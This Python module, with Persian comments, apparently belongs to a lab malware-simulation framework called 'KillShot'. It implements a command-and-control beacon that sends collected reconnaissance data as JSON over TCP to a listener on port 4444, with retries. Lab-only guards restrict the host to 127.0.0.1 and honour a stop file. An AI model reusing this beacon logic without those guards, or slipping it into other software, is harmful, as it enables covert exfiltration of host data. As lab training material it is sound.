import json
import socket
import time
from . import guard, logger

log = logger.get_logger("beacon")


def send_beacon(recon_data: dict, host: str, port: int, timeout: float = 3.0) -> bool:
    """
    یک beacon ارسال می‌کند. True اگر موفق.
    """
    guard.assert_lab()
    host = guard.safe_host(host)  # 🚫 اگر 127.0.0.1 نباشد → PermissionError

    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(timeout)
            s.connect((host, port))
            payload = json.dumps({
                "type": "beacon",
                "module": "KillShot",
                "data": recon_data,
            }).encode("utf-8")
            s.sendall(payload)
        log.warning(f"Beacon ارسال شد → {host}:{port}")
        return True
    except (ConnectionRefusedError, socket.timeout, OSError) as e:
        log.info(f"C2 آماده نیست ({e.__class__.__name__})")
        return False


def beacon_loop(recon_data: dict, host: str, port: int,
                interval: int = 5, max_attempts: int = 3) -> bool:
    """
    تا max_attempts بار تلاش می‌کند؛ هر بار interval ثانیه صبر.
    """
    for attempt in range(1, max_attempts + 1):
        guard._check_stop()  # 🛑 اگر STOP وجود دارد، خروج
        log.info(f"تلاش {attempt}/{max_attempts}...")
        if send_beacon(recon_data, host, port):
            return True
        if attempt < max_attempts:
            time.sleep(interval)
    log.error("Beacon ناموفق بود — listener را روشن کن.")
    return False


def run(cfg: dict, recon_data: dict | None = None) -> bool:
    """نقطه‌ی ورود ماژول Beacon."""
    if recon_data is None:
        # اگر recon اجرا نشده، حداقل اطلاعات را بساز
        from . import recon
        recon_data = recon.collect()

    return beacon_loop(
        recon_data,
        host=cfg.get("host", "127.0.0.1"),
        port=int(cfg.get("port", 4444)),
        interval=int(cfg.get("interval_sec", 5)),
        max_attempts=int(cfg.get("max_attempts", 3)),
    )